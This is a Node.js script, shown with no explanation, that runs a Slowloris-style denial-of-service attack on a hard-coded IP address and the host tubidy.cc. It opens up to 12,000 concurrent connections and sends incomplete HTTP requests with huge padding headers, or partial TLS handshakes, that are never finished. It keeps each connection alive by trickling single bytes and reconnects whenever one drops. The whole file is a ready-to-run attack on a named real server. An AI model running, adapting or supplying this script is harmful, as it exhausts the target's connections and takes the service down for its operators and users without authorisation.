import net from 'node:net';
const port = Number(process.argv[2] || 80);
const conc = Number(process.argv[3] || 12000);
const host = '51.222.249.133';
const pad = 'A'.repeat(30000);
const init = Buffer.from('16030100ff010000fb0303' + '42'.repeat(20), 'hex');
function make(i) {
  const s = net.connect({ host, port, family: 4 });
  s.setNoDelay(true);
  let t = null, closed = false;
  const retry = () => { if (closed) return; closed = true; if (t) clearInterval(t); setTimeout(() => make(i), 120); };
  s.on('error', retry);
  s.on('close', retry);
  s.on('connect', () => {
    if (closed) { try { s.destroy(); } catch (e) {} return; }
    try {
      if (port === 443) s.write(init);
      else s.write('GET /?s=' + i + '-' + Math.random() + ' HTTP/1.1\r\nHost: tubidy.cc\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nX-Pad: ' + pad);
    } catch (e) { retry(); return; }
    t = setInterval(() => { if (closed) return; try { s.write(port === 443 ? 'C' : 'a'); } catch (e) { retry(); } }, 2000);
  });
}
for (let i = 0; i < conc; i++) make(i);
